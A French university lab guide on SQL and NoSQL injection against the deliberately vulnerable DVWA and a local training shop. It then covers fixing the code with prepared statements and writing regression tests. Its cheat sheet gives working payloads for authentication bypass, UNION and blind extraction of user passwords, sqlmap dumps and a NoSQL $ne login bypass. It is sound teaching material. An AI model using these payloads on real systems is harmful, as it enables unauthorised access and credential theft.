# TP : Injection SQL et NoSQL : de l'attaque à la défense

Sécurité des applications · Jour 2

TP pratique sur les injections **SQL** et **NoSQL** : on exploite des applications volontairement vulnérables (**DVWA** et **LeoShop**), puis on corrige le code et on écrit des tests de non-régression.

> **Cadre légal.** Travailler **uniquement** sur DVWA et LeoShop, lancés sur ses propres machines. Lancer une attaque ou `sqlmap` sur un site sans autorisation écrite est un accès frauduleux à un système informatique (art. 323-1 du Code pénal : jusqu'à 3 ans de prison et 100 000 € d'amende). Le réseau et les sites de l'école sont hors périmètre.

---

## Prérequis

- **Node.js ≥ 22** (LeoShop utilise `node:sqlite`) — vérifier : `node --version`
- **Docker** (pour DVWA)
- **Python 3** + **git** (pour sqlmap)
- Un navigateur avec les outils de développement (F12)

---

## Mise en route

### DVWA (Docker)

```bash
docker run --rm -it -p 4280:80 vulnerables/web-dvwa
```

1. Ouvrir http://localhost:4280 — login `admin` / `password`
2. **Setup DVWA** - *Create / Reset Database*, puis se reconnecter
3. **DVWA Security** - *Low* - Submit
4. Ouvrir le menu **SQL Injection**

### LeoShop (Node.js)

```bash
cd leoshop
npm install express
node app.js
```

Ouvrir http://localhost:3000. L'avertissement `ExperimentalWarning: SQLite` est **normal**.
Garder le terminal visible : LeoShop y affiche **chaque requête SQL** exécutée.

### sqlmap

```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
cd sqlmap-dev
python sqlmap.py --version
```

---

## Structure du TP

| Partie | Sujet | Cible |
|--------|-------|-------|
| 0 | Recherche (OWASP Top 10, DVWA, sqlmap, NoSQL) | — |
| 1 | Injection SQL à la main | DVWA (Low) |
| 2 | Automatisation avec sqlmap | DVWA |
| 3 | Attaquer une vraie application | LeoShop |
| 4 | Injection aveugle (blind booléenne) | LeoShop |
| 5 | Injection NoSQL (`$ne`) | LeoShop |
| 6 | Réparer le code | LeoShop |
| 7 | Tests de sécurité automatisés | LeoShop |
| 8 | Revue de code | LeoShop |

Chaque partie se termine par un **checkpoint** : capture d'écran + 2-3 phrases d'explication.

---

## Aide-mémoire des attaques

### DVWA — SQL Injection (Low), champ « User ID »

```
1'                          -> erreur SQL : l'injection est possible
1' OR '1'='1                -> affiche tous les utilisateurs
1' ORDER BY 2 #             -> compte les colonnes (2 ici)
1' UNION SELECT database(), version() #
1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database() #
1' UNION SELECT user, password FROM users #   -> hashs MD5
```

### sqlmap (page SQLi de DVWA)

```bash
python sqlmap.py -u "http://localhost:4280/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=XXXX; security=low" --batch --dbs
python sqlmap.py -u "..." --cookie="..." --batch -D dvwa --tables
python sqlmap.py -u "..." --cookie="..." --batch -D dvwa -T users --dump
```

### LeoShop — login (champ email)

```
admin@leoshop.fr' --        -> commente la vérification du mot de passe
' OR 1=1 --                 -> condition toujours vraie, premier compte = admin
```

### LeoShop — recherche

```
' OR hidden=1 --            -> fait apparaître le produit caché
'                           -> provoque une erreur SQL affichée
' UNION SELECT email, password FROM users --   -> fuite des comptes
```

### LeoShop — injection aveugle (champ recherche)

```
mug%' AND (SELECT length(password) FROM users WHERE email='admin@leoshop.fr')=12 --
mug%' AND substr((SELECT password FROM users WHERE email='admin@leoshop.fr'),1,1)='S' --
```
Résultat affiché = **vrai**, liste vide = **faux**.

### LeoShop — injection NoSQL (API membre)

```bash
curl.exe -X POST http://localhost:3000/api/membre/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'user[$ne]=x&pass[$ne]=x'      # connexion sans aucun identifiant
curl.exe ... -d 'user=admin&pass[$ne]=x'   # admin sans mot de passe
```
> Sous Windows PowerShell : utiliser `curl.exe` et des **apostrophes simples** autour du `-d` (sinon `$ne` est interprété).

---

## Corriger (Partie 6)

Trois principes :

1. **Requêtes préparées** — remplacer la concaténation par des emplacements `?` :
   ```js
   db.prepare("SELECT * FROM users WHERE email = ? AND password = ?").get(email, password);
   db.prepare("SELECT name, price FROM products WHERE hidden = 0 AND name LIKE ?").all("%" + q + "%");
   ```
   Pour le `LIKE`, les `%` vont dans la **valeur**, pas dans la requête.
2. **Forcer le type** — envelopper chaque entrée dans `String(...)` pour neutraliser `{ $ne: ... }`.
3. **Erreurs génériques** — message neutre côté client, détail via `console.error` côté serveur.

Bonus : échapper le HTML avant de réafficher la saisie (ferme la faille XSS de la recherche).

---

## Tests automatisés (Partie 7)

LeoShop corrigé doit tourner sur http://localhost:3000, puis :

```bash
node --test securite.test.js
```

- Version **vulnérable** : 6 tests échouent, 3 passent (les « usage normal »).
- Version **corrigée** : 9/9 passent.

Les tests rejouent les attaques à chaque modification du code : ils rattrapent une **régression** qu'une relecture à l'œil laisserait passer.

---

## Ce qui reste à sécuriser après les injections

Corriger l'injection est **nécessaire mais pas suffisant**. Restent notamment :

- mots de passe stockés **en clair** → hasher avec **bcrypt / argon2** (salé) ;
- la recherche réaffiche la saisie → **XSS** tant que le HTML n'est pas échappé ;
- **aucune session / authentification** réelle → contrôle d'accès cosmétique ;
- pas d'**en-têtes de sécurité** ni de HTTPS → `helmet`, CSP, HSTS ;
- pas de **limitation des tentatives** → brute-force possible.

---

## Fichiers du projet

- `app.js` - LeoShop (mini-boutique vulnérable, à corriger en Partie 6)
- `securite.test.js` - tests de sécurité (lanceur intégré de Node)
- `README.md` - ce fichier
